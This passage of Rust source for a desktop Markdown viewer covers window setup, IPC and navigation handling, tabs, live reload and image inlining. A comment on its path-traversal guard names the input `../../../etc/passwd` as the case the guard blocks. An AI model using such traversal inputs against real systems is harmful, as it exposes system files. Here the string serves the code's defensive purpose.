use muda::{Menu, PredefinedMenuItem, Submenu};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};
use tao::event::{Event, WindowEvent};
use tao::event_loop::{ControlFlow, EventLoop, EventLoopBuilder};
use tao::window::WindowBuilder;
use wry::WebViewBuilder;

use crate::core::links::NavDecision;
use crate::core::markdown::parse_markdown;
use crate::core::sanitize::sanitize_document_html;
use crate::core::toc;
use crate::vlog;

/// Whether remote images are inlined while the page is built, or left as URLs
/// for the engine to fetch after the Markdown has been laid out.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ImageLoading {
    /// `--export html`: one self-contained file, no network at read time.
    Inline,
    /// The window: render text first, let WebKit fetch remote images in
    /// parallel with native lazy loading.
    Async,
}

/// Events the page can send back to the native event loop.
enum UserEvent {
    Quit,
    /// Scroll to a heading: `#anchor` links are handled natively instead of
    /// letting the window navigate (#55).
    ScrollToAnchor(String),
    /// Load another local Markdown document in this window (#55).
    OpenDocument(PathBuf),
    /// Pick a directory and replace the document with its first Markdown file.
    OpenFolder,
    /// Open a directory handed to the app by Finder.
    OpenFolderAt(PathBuf),
    /// Select a document from the sidebar's file list.
    OpenFile(PathBuf),
    /// Open a document in a new tab, keeping the current one.
    OpenFileNewTab(PathBuf),
    /// Open a document with two or three columns of paged preview.
    OpenFileColumns(PathBuf, u8),
    /// The page switched to an already open tab.
    ActivateTab(PathBuf),
    /// The page closed one of its tabs.
    CloseTab(PathBuf),
}

#[derive(Debug, PartialEq, Eq)]
enum IpcCommand {
    Quit,
    OpenFolder,
    OpenFile(PathBuf),
    OpenFileNewTab(PathBuf),
    OpenFileColumns(PathBuf, u8),
    ActivateTab(PathBuf),
    CloseTab(PathBuf),
}

/// Resolve a CLI argument that may be a file or a directory. A directory opens
/// its first Markdown file and carries the folder context for the file list.
fn resolve_initial_document(
    input: &Path,
) -> Result<(PathBuf, Option<FolderContext>), Box<dyn std::error::Error>> {
    let canonical = std::fs::canonicalize(input).unwrap_or_else(|_| {
        std::env::current_dir().map_or_else(|_| input.to_path_buf(), |cwd| cwd.join(input))
    });
    if canonical.is_dir() {
        let folder = FolderContext::from_root(&canonical, true, true);
        let first = folder
            .first_markdown()
            .map(Path::to_path_buf)
            .ok_or_else(|| {
                format!(
                    "no Markdown files found in folder '{}'",
                    canonical.display()
                )
            })?;
        return Ok((first, Some(folder)));
    }
    // Piped documents live in a temp directory full of other temp documents;
    // showing that as a "folder" would be noise.
    let folder = if canonical.starts_with(std::env::temp_dir().join("mdr")) {
        None
    } else {
        Some(FolderContext::for_file(&canonical))
    };
    Ok((canonical, folder))
}

/// Build the first page of a folder: its preferred Markdown file and the
/// sidebar's file list.
fn render_folder_start(
    dir: &Path,
) -> Result<(PathBuf, String, FolderContext), Box<dyn std::error::Error>> {
    let folder = FolderContext::from_root(dir, true, true);
    let first = folder
        .first_markdown()
        .map(Path::to_path_buf)
        .ok_or_else(|| format!("no Markdown files found in folder '{}'", dir.display()))?;
    let content = std::fs::read_to_string(&first)?;
    let base_dir = first
        .parent()
        .map_or_else(|| dir.to_path_buf(), std::path::Path::to_path_buf);
    let body = resolve_local_images_async(
        &expand_remote_image_links_async(&parse_markdown(&content)),
        &base_dir,
    );
    let page = build_page_for(
        &body,
        &toc::extract_toc(&content),
        crate::core::theme(),
        false,
        Some(&first),
        true,
        Some(&folder),
    );
    Ok((first, page, folder))
}

/// Render `file_path` to the page `run` would load, without opening a window,
/// for `--export html`; `allow_connect` is `--allow-connect`.
pub fn export(file_path: &Path, allow_connect: bool) -> Result<String, Box<dyn std::error::Error>> {
    let (canonical_file, _folder) = resolve_initial_document(file_path)?;
    // A piped document lives in a temp file; its images do not.
    let base_dir = crate::core::document_base_dir(&canonical_file);
    let markdown = std::fs::read_to_string(&canonical_file)?;
    let body = resolve_local_images(
        &expand_remote_image_links(&parse_markdown(&markdown)),
        &base_dir,
    );
    Ok(build_page_for(
        &body,
        &toc::extract_toc(&markdown),
        crate::core::theme(),
        allow_connect,
        Some(&canonical_file),
        false,
        None,
    ))
}

pub fn run(file_path: PathBuf) -> Result<(), Box<dyn std::error::Error>> {
    // Canonicalize the file path first so parent() always gives an absolute directory.
    // Without this, a bare filename like "README.md" gives parent() = "" (empty),
    // which breaks relative image resolution when CWD differs from expected.
    let (canonical_file, folder) = resolve_initial_document(&file_path)?;
    // A piped document lives in a temp file; its images do not.
    let base_dir = crate::core::document_base_dir(&canonical_file);
    let markdown_content = std::fs::read_to_string(&canonical_file)?;
    vlog!("webview: file_path={}", file_path.display());
    vlog!("webview: base_dir={}", base_dir.display());
    vlog!(
        "webview: markdown_content length={} bytes",
        markdown_content.len()
    );
    let html_body = parse_markdown(&markdown_content);
    vlog!("webview: html_body length={} bytes", html_body.len());
    // In verbose mode, dump all <img> tags found in the HTML
    if crate::core::verbose() {
        use std::sync::OnceLock;
        static RE_VERBOSE: OnceLock<regex::Regex> = OnceLock::new();
        let re_verbose = RE_VERBOSE.get_or_init(|| regex::Regex::new(r"<img\s[^>]*?>").unwrap());
        for cap in re_verbose.find_iter(&html_body) {
            let tag = cap.as_str();
            if tag.len() > 200 {
                vlog!("webview: found <img> tag: {}...", &tag[..200]);
            } else {
                vlog!("webview: found <img> tag: {}", tag);
            }
        }
    }
    let html_body =
        resolve_local_images_async(&expand_remote_image_links_async(&html_body), &base_dir);
    let toc_entries = toc::extract_toc(&markdown_content);
    let full_html = build_page_for(
        &html_body,
        &toc_entries,
        crate::core::theme(),
        false,
        Some(&canonical_file),
        true,
        folder.as_ref(),
    );

    let watch = crate::core::watcher::watch_file(&canonical_file)?;

    let (icon_rgba, icon_w, icon_h) = crate::core::icon::load_icon_rgba();

    let event_loop: EventLoop<UserEvent> = EventLoopBuilder::with_user_event().build();
    let quit_proxy = event_loop.create_proxy();
    let nav_proxy = event_loop.create_proxy();
    let open_proxy = event_loop.create_proxy();
    let folder_proxy = event_loop.create_proxy();
    let file_proxy = event_loop.create_proxy();

    // The document currently on screen, shared with the navigation handler so
    // relative links keep resolving after another file has been opened.
    let current_doc = Arc::new(Mutex::new(canonical_file.clone()));
    let nav_doc = Arc::clone(&current_doc);

    // WebView2 implements `NavigateToString` — what wry uses for both
    // `with_html` and `load_html` — as a navigation to a
    // `data:text/html;charset=utf-8;base64,…` URL, which the handler below
    // refuses as untrusted. Without this one-shot flag the initial page would
    // be cancelled and the window would stay blank on Windows. It starts armed
    // for the first load and is re-armed before every `load_html` mdr performs.
    let internal_page_load = Arc::new(AtomicBool::new(cfg!(target_os = "windows")));
    let page_load_for_nav = Arc::clone(&internal_page_load);

    // Create a native Edit menu so that Cmd+C/Ctrl+C/V/X/A work on all platforms
    let menu = Menu::new();
    // On macOS the first submenu is the application menu; it gives Cmd+Q and
    // Cmd+W their standard behaviour. Elsewhere the quit shortcut travels
    // through IPC instead (see UserEvent::Quit).
    let app_menu = Submenu::new("行间", true);
    let _ = app_menu.append_items(&[
        &PredefinedMenuItem::close_window(None),
        &PredefinedMenuItem::quit(None),
    ]);
    let _ = menu.append(&app_menu);
    let edit_menu = Submenu::new("Edit", true);
    let _ = edit_menu.append_items(&[
        &PredefinedMenuItem::cut(None),
        &PredefinedMenuItem::copy(None),
        &PredefinedMenuItem::paste(None),
        &PredefinedMenuItem::select_all(None),
    ]);
    let _ = menu.append(&edit_menu);

    let mut window_builder = WindowBuilder::new()
        .with_title(window_title_for(&canonical_file))
        .with_inner_size(tao::dpi::LogicalSize::new(1280.0, 880.0))
        .with_min_inner_size(tao::dpi::LogicalSize::new(920.0, 620.0))
        .with_window_icon(Some(
            tao::window::Icon::from_rgba(icon_rgba, icon_w, icon_h).unwrap(),
        ));
    // Start on the screen the user is looking at. macOS otherwise cascades a
    // new window from an off-screen point when the previous one was moved.
    if let Some(monitor) = event_loop.primary_monitor() {
        let scale = monitor.scale_factor();
        let origin = monitor.position().to_logical::<f64>(scale);
        let screen = monitor.size().to_logical::<f64>(scale);
        let width = 1280.0_f64.min(screen.width - 48.0);
        let height = 880.0_f64.min(screen.height - 96.0);
        if width > 0.0 && height > 0.0 {
            window_builder = window_builder
                .with_inner_size(tao::dpi::LogicalSize::new(width, height))
                .with_position(tao::dpi::LogicalPosition::new(
                    origin.x + (screen.width - width) / 2.0,
                    origin.y + (screen.height - height) / 2.0,
                ));
        }
    }
    let window = window_builder.build(&event_loop)?;

    // On macOS, init the menu for the app so Cmd+C/V/X/A work via the responder chain
    #[cfg(target_os = "macos")]
    menu.init_for_nsapp();

    let ipc_handler =
        move |request: wry::http::Request<String>| match parse_ipc_command(request.body()) {
            Some(IpcCommand::Quit) => {
                let _ = quit_proxy.send_event(UserEvent::Quit);
            }
            Some(IpcCommand::OpenFolder) => {
                let _ = folder_proxy.send_event(UserEvent::OpenFolder);
            }
            Some(IpcCommand::OpenFile(path)) => {
                let _ = file_proxy.send_event(UserEvent::OpenFile(path));
            }
            Some(IpcCommand::OpenFileNewTab(path)) => {
                let _ = file_proxy.send_event(UserEvent::OpenFileNewTab(path));
            }
            Some(IpcCommand::OpenFileColumns(path, columns)) => {
                let _ = file_proxy.send_event(UserEvent::OpenFileColumns(path, columns));
            }
            Some(IpcCommand::ActivateTab(path)) => {
                let _ = file_proxy.send_event(UserEvent::ActivateTab(path));
            }
            Some(IpcCommand::CloseTab(path)) => {
                let _ = file_proxy.send_event(UserEvent::CloseTab(path));
            }
            None => {}
        };

    // Nothing but mdr's own document may ever be loaded in this window: a link
    // used to replace the document with no way back (#55), and a hostile
    // document could navigate to an attacker-controlled page (#62).
    let navigation_handler = move |url: String| {
        let doc = nav_doc
            .lock()
            .map_or_else(|_| PathBuf::new(), |d| d.clone());
        // Check the URL first: an `about:blank` navigation the engine emits
        // before the page must not spend the exemption meant for the page.
        let decision =
            if is_engine_page_load(&url) && page_load_for_nav.swap(false, Ordering::SeqCst) {
                NavDecision::Allow
            } else {
                navigation_decision(&url, &doc)
            };
        match decision {
            NavDecision::Allow => true,
            NavDecision::Anchor(anchor) => {
                let _ = nav_proxy.send_event(UserEvent::ScrollToAnchor(anchor));
                false
            }
            NavDecision::OpenExternally(target) => {
                open_in_system_browser(&target);
                false
            }
            NavDecision::OpenDocument(path) => {
                let _ = nav_proxy.send_event(UserEvent::OpenDocument(path));
                false
            }
            NavDecision::Block => {
                vlog!("navigation refused: {}", url);
                false
            }
        }
    };

    #[cfg(target_os = "linux")]
    let webview = {
        use tao::platform::unix::WindowExtUnix;
        use wry::WebViewBuilderExtUnix;
        let vbox = window.default_vbox().unwrap();
        WebViewBuilder::new()
            .with_html(&full_html)
            .with_clipboard(true)
            .with_devtools(true)
            .with_ipc_handler(ipc_handler)
            .with_navigation_handler(navigation_handler)
            .build_gtk(vbox)?
    };
    #[cfg(not(target_os = "linux"))]
    let webview = WebViewBuilder::new()
        .with_html(&full_html)
        .with_clipboard(true)
        .with_devtools(true)
        .with_ipc_handler(ipc_handler)
        .with_navigation_handler(navigation_handler)
        .build(&window)?;

    // Every document open in a tab keeps its own watch, so a live reload only
    // re-renders the tab whose file changed.
    let mut tabs: Vec<OpenTab> = vec![OpenTab {
        path: canonical_file,
        base_dir,
        folder,
        watch: Some(watch),
    }];

    event_loop.run(move |event, _, control_flow| {
        *control_flow = ControlFlow::Wait;

        // Check every open document for changes.
        for tab in &mut tabs {
            let mut changed = false;
            if let Some(watch) = tab.watch.as_ref() {
                while watch.changes().try_recv().is_ok() {
                    changed = true;
                }
            }
            if !changed {
                continue;
            }
            let Ok(content) = std::fs::read_to_string(&tab.path) else {
                continue;
            };
            if let Some(folder) = tab.folder.as_mut() {
                folder.refresh();
            }
            let payload = tab_payload(
                &content,
                &tab.base_dir,
                Some(&tab.path),
                tab.folder.as_ref(),
            );
            let _ = webview.evaluate_script(&update_tab_script(&payload));
        }

        match event {
            Event::Opened { urls } => {
                // A document opened from Finder or `open -a`. macOS delivers it
                // as an Apple Event rather than an argv entry.
                if let Some(path) = urls.iter().find_map(|url| url.to_file_path().ok()) {
                    if path.is_dir() {
                        let _ = open_proxy.send_event(UserEvent::OpenFolderAt(path));
                    } else {
                        let _ = open_proxy.send_event(UserEvent::OpenDocument(path));
                    }
                }
            }
            Event::WindowEvent {
                event: WindowEvent::CloseRequested,
                ..
            } => *control_flow = ControlFlow::Exit,
            Event::UserEvent(UserEvent::Quit) => *control_flow = ControlFlow::Exit,
            Event::UserEvent(UserEvent::ScrollToAnchor(anchor)) => {
                let _ = webview.evaluate_script(&scroll_to_anchor_script(&anchor));
            }
            Event::UserEvent(UserEvent::OpenFile(path)) => {
                let Ok(path) = std::fs::canonicalize(&path) else {
                    return;
                };
                open_in_active_tab(&mut tabs, &current_doc, &window, &webview, &path, true);
            }
            Event::UserEvent(UserEvent::OpenDocument(path)) => {
                let path = std::fs::canonicalize(&path).unwrap_or(path);
                open_in_active_tab(&mut tabs, &current_doc, &window, &webview, &path, false);
            }
            Event::UserEvent(UserEvent::OpenFileNewTab(path)) => {
                let Ok(path) = std::fs::canonicalize(&path) else {
                    return;
                };
                open_in_new_tab(&mut tabs, &current_doc, &window, &webview, &path, 1, true);
            }
            Event::UserEvent(UserEvent::OpenFileColumns(path, columns)) => {
                let Ok(path) = std::fs::canonicalize(&path) else {
                    return;
                };
                open_in_new_tab(
                    &mut tabs,
                    &current_doc,
                    &window,
                    &webview,
                    &path,
                    columns,
                    true,
                );
            }
            Event::UserEvent(UserEvent::ActivateTab(path)) => {
                if tabs.iter().any(|tab| tab.path == path) {
                    set_active_path(&current_doc, &path);
                    set_window_title(&window, &path);
                }
            }
            Event::UserEvent(UserEvent::CloseTab(path)) => {
                // The page keeps at least one tab; dropping the entry also
                // drops that document's watch.
                if tabs.len() > 1 {
                    tabs.retain(|tab| tab.path != path);
                }
            }
            Event::UserEvent(UserEvent::OpenFolder) => {
                let Some(dir) = rfd::FileDialog::new()
                    .set_title("打开 Markdown 文件夹")
                    .pick_folder()
                else {
                    return;
                };
                match render_folder_start(&dir) {
                    Ok((first, page, new_folder)) => {
                        arm_internal_page_load(&internal_page_load);
                        let _ = webview.load_html(&page);
                        let new_base = crate::core::document_base_dir(&first);
                        let new_watch = crate::core::watcher::watch_file(&first).ok();
                        tabs = vec![OpenTab {
                            path: first.clone(),
                            base_dir: new_base,
                            folder: Some(new_folder),
                            watch: new_watch,
                        }];
                        set_active_path(&current_doc, &first);
                        set_window_title(&window, &first);
                    }
                    Err(error) => {
                        let _ = webview.evaluate_script(&notify_script(&error.to_string()));
                    }
                }
            }
            Event::UserEvent(UserEvent::OpenFolderAt(dir)) => match render_folder_start(&dir) {
                Ok((first, page, new_folder)) => {
                    arm_internal_page_load(&internal_page_load);
                    let _ = webview.load_html(&page);
                    let new_base = crate::core::document_base_dir(&first);
                    let new_watch = crate::core::watcher::watch_file(&first).ok();
                    tabs = vec![OpenTab {
                        path: first.clone(),
                        base_dir: new_base,
                        folder: Some(new_folder),
                        watch: new_watch,
                    }];
                    set_active_path(&current_doc, &first);
                    set_window_title(&window, &first);
                }
                Err(error) => {
                    let _ = webview.evaluate_script(&notify_script(&error.to_string()));
                }
            },
            _ => {}
        }
    });
}

/// A document the page shows in one of its tabs, and the file watch that keeps
/// it live. Dropping the value stops the watch.
struct OpenTab {
    path: PathBuf,
    base_dir: PathBuf,
    folder: Option<FolderContext>,
    watch: Option<crate::core::watcher::Watch>,
}

impl OpenTab {
    fn open(path: PathBuf, folder: Option<FolderContext>) -> Self {
        let base_dir = crate::core::document_base_dir(&path);
        let watch = crate::core::watcher::watch_file(&path).ok();
        Self {
            path,
            base_dir,
            folder,
            watch,
        }
    }
}

/// The tab whose document is on screen, found by path rather than by index so
/// the page and the native side cannot drift apart when tabs are reordered.
fn active_tab_index(tabs: &[OpenTab], path: &Path) -> Option<usize> {
    tabs.iter().position(|tab| tab.path == path)
}

fn set_active_path(current_doc: &Arc<Mutex<PathBuf>>, path: &Path) {
    if let Ok(mut doc) = current_doc.lock() {
        doc.clone_from(&path.to_path_buf());
    }
}

fn window_title_for(path: &Path) -> String {
    format!(
        "行间 · {}",
        path.file_name()
            .map_or_else(|| "Markdown".into(), |name| name.to_string_lossy())
    )
}

fn set_window_title(window: &tao::window::Window, path: &Path) {
    window.set_title(&window_title_for(path));
}

/// The folder a tab should show: reuse the current one when the document is
/// inside it, otherwise build the sibling list around the document's directory.
fn folder_for_document(path: &Path, current: Option<&FolderContext>) -> Option<FolderContext> {
    match current {
        Some(folder) if folder.contains(path) => Some(folder.clone()),
        _ => Some(FolderContext::for_file(path)),
    }
}

fn payload_for_file(path: &Path, folder: Option<&FolderContext>) -> Option<serde_json::Value> {
    let content = std::fs::read_to_string(path).ok()?;
    let base_dir = crate::core::document_base_dir(path);
    Some(tab_payload(&content, &base_dir, Some(path), folder))
}

/// Load a document into the tab on screen, replacing what it showed.
fn open_in_active_tab(
    tabs: &mut [OpenTab],
    current_doc: &Arc<Mutex<PathBuf>>,
    window: &tao::window::Window,
    webview: &wry::WebView,
    path: &Path,
    require_folder: bool,
) {
    if !path.is_file() || !is_markdown_extension(path) {
        return;
    }
    let active = current_doc
        .lock()
        .map_or_else(|_| PathBuf::new(), |doc| doc.clone());
    let Some(index) = active_tab_index(tabs, &active) else {
        return;
    };
    if path == active.as_path() {
        return;
    }
    if tabs.iter().any(|tab| tab.path == path) {
        let _ = webview.evaluate_script(&activate_tab_script(path));
        set_active_path(current_doc, path);
        set_window_title(window, path);
        return;
    }
    if require_folder {
        let allowed = tabs[index]
            .folder
            .as_ref()
            .is_none_or(|folder| folder.contains(path));
        if !allowed {
            vlog!("refused file-list path: {}", path.display());
            return;
        }
    }
    let folder = folder_for_document(path, tabs[index].folder.as_ref());
    let Some(payload) = payload_for_file(path, folder.as_ref()) else {
        vlog!("cannot read document: {}", path.display());
        return;
    };
    tabs[index] = OpenTab::open(path.to_path_buf(), folder);
    let _ = webview.evaluate_script(&replace_active_tab_script(&payload));
    set_active_path(current_doc, path);
    set_window_title(window, path);
}

/// Open a document in a new tab, or bring its existing tab forward.
fn open_in_new_tab(
    tabs: &mut Vec<OpenTab>,
    current_doc: &Arc<Mutex<PathBuf>>,
    window: &tao::window::Window,
    webview: &wry::WebView,
    path: &Path,
    columns: u8,
    require_folder: bool,
) {
    if !path.is_file() || !is_markdown_extension(path) {
        return;
    }
    if tabs.iter().any(|tab| tab.path == path) {
        let _ = webview.evaluate_script(&activate_tab_script(path));
        if columns > 1 {
            let _ = webview.evaluate_script(&set_tab_columns_script(path, columns));
        }
        set_active_path(current_doc, path);
        set_window_title(window, path);
        return;
    }
    let active = current_doc
        .lock()
        .map_or_else(|_| PathBuf::new(), |doc| doc.clone());
    let current_folder =
        active_tab_index(tabs, &active).and_then(|index| tabs[index].folder.clone());
    if require_folder {
        let allowed = current_folder
            .as_ref()
            .is_none_or(|folder| folder.contains(path));
        if !allowed {
            vlog!("refused file-list path: {}", path.display());
            return;
        }
    }
    let folder = folder_for_document(path, current_folder.as_ref());
    let Some(payload) = payload_for_file(path, folder.as_ref()) else {
        vlog!("cannot read document: {}", path.display());
        return;
    };
    tabs.push(OpenTab::open(path.to_path_buf(), folder));
    let _ = webview.evaluate_script(&add_tab_script(&payload, columns, true));
    set_active_path(current_doc, path);
    set_window_title(window, path);
}

/// Load another document into the active tab, keeping its columns and scroll
/// state. The fallback covers a page whose tab layer failed to start.
fn replace_active_tab_script(payload: &serde_json::Value) -> String {
    let payload = payload.to_string();
    format!(
        "(function(){{var p={payload};if(window.mdrTabs){{window.mdrTabs.replaceActive(p);}}else{{var c=document.querySelector('.content');if(c)c.innerHTML=p.content;var t=document.querySelector('#tocList');if(t)t.innerHTML=p.toc;if(window.mdrOnContentChange)window.mdrOnContentChange(p.meta);if(window.addCopyButtons)window.addCopyButtons();}}}})();"
    )
}

/// Render one document for a tab: the article markup, the table of contents,
/// and the chrome metadata. Shared by the first page, a new tab and a live
/// reload.
fn tab_payload(
    markdown: &str,
    base_dir: &Path,
    path: Option<&Path>,
    folder: Option<&FolderContext>,
) -> serde_json::Value {
    let body = resolve_local_images_async(
        &expand_remote_image_links_async(&parse_markdown(markdown)),
        base_dir,
    );
    let toc_entries = toc::extract_toc(markdown);
    let parts = render_content(&body, &toc_entries, path, folder);
    serde_json::json!({
        "meta": parts.info.meta_value(),
        "content": parts.content,
        "toc": parts.toc,
    })
}

/// Add a document as a new tab. `columns` is 1, 2 or 3; the page falls back to
/// swapping the active document when the tab layer is unavailable.
fn add_tab_script(payload: &serde_json::Value, columns: u8, activate: bool) -> String {
    let mut payload = payload.clone();
    if let Some(object) = payload.as_object_mut() {
        object.insert("columns".to_string(), serde_json::json!(columns));
        object.insert("activate".to_string(), serde_json::json!(activate));
    }
    let payload = payload.to_string();
    format!(
        "(function(){{var p={payload};if(window.mdrTabs){{window.mdrTabs.add(p);}}else{{var c=document.querySelector('.content');if(c)c.innerHTML=p.content;if(window.mdrOnContentChange)window.mdrOnContentChange(p.meta);}}}})();"
    )
}

/// Replace one tab's content after its file changed on disk.
fn update_tab_script(payload: &serde_json::Value) -> String {
    let payload = payload.to_string();
    format!(
        "(function(){{var p={payload};if(window.mdrTabs){{window.mdrTabs.update(p);}}else{{var c=document.querySelector('.content');if(c)c.innerHTML=p.content;if(window.mdrOnContentChange)window.mdrOnContentChange(p.meta);}}}})();"
    )
}

fn activate_tab_script(path: &Path) -> String {
    let path =
        serde_json::to_string(&path.to_string_lossy()).unwrap_or_else(|_| "\"\"".to_string());
    format!("(function(){{if(window.mdrTabs)window.mdrTabs.activate({path});}})();")
}

fn set_tab_columns_script(path: &Path, columns: u8) -> String {
    let path =
        serde_json::to_string(&path.to_string_lossy()).unwrap_or_else(|_| "\"\"".to_string());
    format!("(function(){{if(window.mdrTabs)window.mdrTabs.setColumns({path},{columns});}})();")
}

/// The script that scrolls to a heading, for `#anchor` links the navigation
/// handler refused to turn into a real navigation.
fn scroll_to_anchor_script(anchor: &str) -> String {
    let id = serde_json::to_string(anchor).unwrap_or_else(|_| "\"\"".to_string());
    format!(
        "(function() {{ var el = document.getElementById({id}); if (el) el.scrollIntoView({{ behavior: 'smooth', block: 'start' }}); }})();"
    )
}

/// Turn a standalone Markdown link that points at an image into an image.
///
/// AI-generated notes often write `[image](https://…/shot.png)` or paste a
/// bare URL as a link instead of using `![]()`. The HTML pipeline sees an
/// anchor, not an image, so it used to stay a link. Only paragraphs that
/// contain nothing but one remote link are considered, and the response must
/// actually be an image: a normal link to a web page is left alone.
fn expand_remote_image_links(html: &str) -> String {
    use std::sync::OnceLock;
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        regex::Regex::new(r#"(?s)<p>\s*<a\s+href="([^"]+)"[^>]*>(.*?)</a>\s*</p>"#)
            .expect("valid linked-image regex")
    });
    static TAGS: OnceLock<regex::Regex> = OnceLock::new();
    let tags = TAGS.get_or_init(|| regex::Regex::new(r"<[^>]*>").expect("valid tag regex"));

    re.replace_all(html, |caps: &regex::Captures| {
        let href = unescape_url_entities(&caps[1]);
        if !crate::core::net::is_remote_url(&href) {
            return caps[0].to_string();
        }
        let text = tags.replace_all(&caps[2], "").trim().to_string();
        if !looks_like_image_link(&href, &text) {
            return caps[0].to_string();
        }
        let Some(data_uri) = crate::core::net::remote_image_data_uri(&href) else {
            return caps[0].to_string();
        };
        let alt = escape_attr(&text);
        if href.to_ascii_lowercase().contains("favicon") {
            format!(
                r#"<p class="link-icon"><img src="{data_uri}" alt="{alt}" class="linked-icon"></p>"#
            )
        } else {
            format!(r#"<p><img src="{data_uri}" alt="{alt}" class="linked-image"></p>"#)
        }
    })
    .to_string()
}

/// The async counterpart of [`expand_remote_image_links`]: turn a likely
/// image link into an `<img>` immediately, without waiting for a download.
/// The URL is kept as the image source; `data-fallback-href` lets the page
/// restore the original link if the URL turns out to be a normal page or the
/// download fails.
fn expand_remote_image_links_async(html: &str) -> String {
    use std::sync::OnceLock;
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    let re = RE.get_or_init(|| {
        regex::Regex::new(r#"(?s)<p>\s*<a\s+href="([^"]+)"[^>]*>(.*?)</a>\s*</p>"#)
            .expect("valid linked-image regex")
    });
    static TAGS: OnceLock<regex::Regex> = OnceLock::new();
    let tags = TAGS.get_or_init(|| regex::Regex::new(r"<[^>]*>").expect("valid tag regex"));

    re.replace_all(html, |caps: &regex::Captures| {
        let href = unescape_url_entities(&caps[1]);
        if !crate::core::net::is_remote_url(&href) {
            return caps[0].to_string();
        }
        let text = tags.replace_all(&caps[2], "").trim().to_string();
        if !looks_like_image_link(&href, &text) {
            return caps[0].to_string();
        }
        let src = escape_attr(&href);
        let alt = escape_attr(&text);
        let fallback = escape_attr(&href);
        if href.to_ascii_lowercase().contains("favicon") {
            format!(
                r#"<p class="link-icon"><img src="{src}" alt="{alt}" class="linked-icon" data-fallback-href="{fallback}" data-fallback-text="{alt}" loading="lazy" decoding="async" referrerpolicy="no-referrer"></p>"#
            )
        } else {
            format!(
                r#"<p><img src="{src}" alt="{alt}" class="linked-image" data-fallback-href="{fallback}" data-fallback-text="{alt}" loading="lazy" decoding="async" referrerpolicy="no-referrer"></p>"#
            )
        }
    })
    .to_string()
}

fn looks_like_image_link(href: &str, text: &str) -> bool {
    let lower = href.to_ascii_lowercase();
    let path = lower.split(['?', '#']).next().unwrap_or(&lower);
    const EXTENSIONS: &[&str] = &[
        ".png", ".jpg", ".jpeg", ".gif", ".webp", ".svg", ".bmp", ".ico", ".avif", ".jxl",
    ];
    if EXTENSIONS.iter().any(|ext| path.ends_with(ext)) {
        return true;
    }
    if [
        "favicon",
        "/images/",
        "/image/",
        "images.",
        "image.",
        "img.",
        "/img/",
        "static-rsc",
        "purpose=inline",
    ]
    .iter()
    .any(|needle| lower.contains(needle))
    {
        return true;
    }
    let label = text.trim().to_ascii_lowercase();
    matches!(
        label.as_str(),
        "image"
            | "img"
            | "photo"
            | "picture"
            | "screenshot"
            | "cover"
            | "banner"
            | "poster"
            | "图片"
            | "图像"
            | "照片"
            | "封面"
            | "海报"
    )
}

/// Add the attributes that make a remote image load after the document is
/// laid out, without duplicating any the author already wrote.
fn async_image_tag(tag: &str) -> String {
    let mut out = tag.to_string();
    for attr in [
        "loading=\"lazy\"",
        "decoding=\"async\"",
        "referrerpolicy=\"no-referrer\"",
    ] {
        let name = attr.split('=').next().unwrap_or(attr);
        if !out.to_ascii_lowercase().contains(&format!(" {name}=")) {
            out = out.replacen('>', &format!(" {attr}>"), 1);
        }
    }
    out
}

/// Resolve local image paths to inline base64 data URIs.
/// wry's `with_html()` does not allow loading file:// URLs, so we must embed images directly.
/// SVG files are rasterized to PNG first (to avoid executing embedded scripts/links).
/// Handles both `<img src="...">` and `<img alt="..." src="...">` attribute orders.
fn resolve_local_images(html: &str, base_dir: &std::path::Path) -> String {
    resolve_local_images_with_mode(html, base_dir, ImageLoading::Inline)
}

/// Local files are always inlined because a null-origin page cannot read them.
/// Remote files are left as URLs in Async mode and gain native lazy-loading
/// attributes; Inline mode keeps the old download-and-base64 path.
fn resolve_local_images_async(html: &str, base_dir: &std::path::Path) -> String {
    resolve_local_images_with_mode(html, base_dir, ImageLoading::Async)
}

fn resolve_local_images_with_mode(
    html: &str,
    base_dir: &std::path::Path,
    mode: ImageLoading,
) -> String {
    use std::sync::OnceLock;
    vlog!("resolve_local_images: base_dir={}", base_dir.display());
    // Match the entire <img ...> tag with src="..." anywhere inside
    static RE: OnceLock<regex::Regex> = OnceLock::new();
    let re = RE.get_or_init(|| regex::Regex::new(r#"<img\s[^>]*?src="([^"]+)"[^>]*?>"#).unwrap());
    static RE_SRC: OnceLock<regex::Regex> = OnceLock::new();
    let re_src = RE_SRC.get_or_init(|| regex::Regex::new(r#"src="[^"]+""#).unwrap());
    re.replace_all(html, |caps: &regex::Captures| {
        let full_tag = &caps[0];
        let src = &caps[1];
        vlog!("  IMG src={:?}", src);
        // Remote images: the CSP only allows `img-src data:`, so they are
        // downloaded and inlined like local ones (#60). When the download
        // fails — offline mode, network error, non-image answer — the URL is
        // left alone and the browser simply shows a broken image.
        if crate::core::net::is_remote_url(src) {
            if mode == ImageLoading::Async {
                return async_image_tag(full_tag);
            }
            return match crate::core::net::remote_image_data_uri(&unescape_url_entities(src)) {
                Some(data_uri) => {
                    vlog!("    → remote image inlined ({} bytes)", data_uri.len());
                    re_src
                        .replace(full_tag, format!("src=\"{data_uri}\"").as_str())
                        .to_string()
                }
                None => {
                    vlog!("    → remote image left as-is");
                    full_tag.to_string()
                }
            };
        }
        // Skip what is already inlined, and file:// URLs mdr does not resolve.
        if src.starts_with("data:") || src.starts_with("file://") {
            vlog!("    → skipped (data/file URL)");
            return full_tag.to_string();
        }
        // URL-decode the src path (comrak may percent-encode spaces etc.)
        let decoded_src = percent_decode(src);
        // Resolve relative path
        let abs_path = base_dir.join(&decoded_src);
        vlog!("    abs_path={}", abs_path.display());
        vlog!("    exists={}", abs_path.exists());
        // Path traversal protection. The allowed root is the enclosing project,
        // not the directory of the Markdown file, so `docs/page.md` can show
        // `../images/logo.png` (#61) while `../../../etc/passwd` stays out.
        if abs_path.exists() && !crate::core::paths::is_within_image_root(&abs_path, base_dir) {
            vlog!(
                "    → BLOCKED (path traversal: {} escapes the project of {})",
                abs_path.display(),
                base_dir.display()
            );
            return full_tag.to_string();
        }
        if abs_path.exists() {
            if let Err(e) = crate::core::image_validation::validate_image_file(&abs_path) {
                vlog!("    → INVALID image: {}", e);
                return format!(
                    "<span style=\"color:red;\">[⚠ Invalid image: {} — {}]</span>",
                    abs_path.file_name().unwrap_or_default().to_string_lossy(),
                    e
                );
            }
            let is_svg = abs_path
                .extension()
                .and_then(|e| e.to_str())
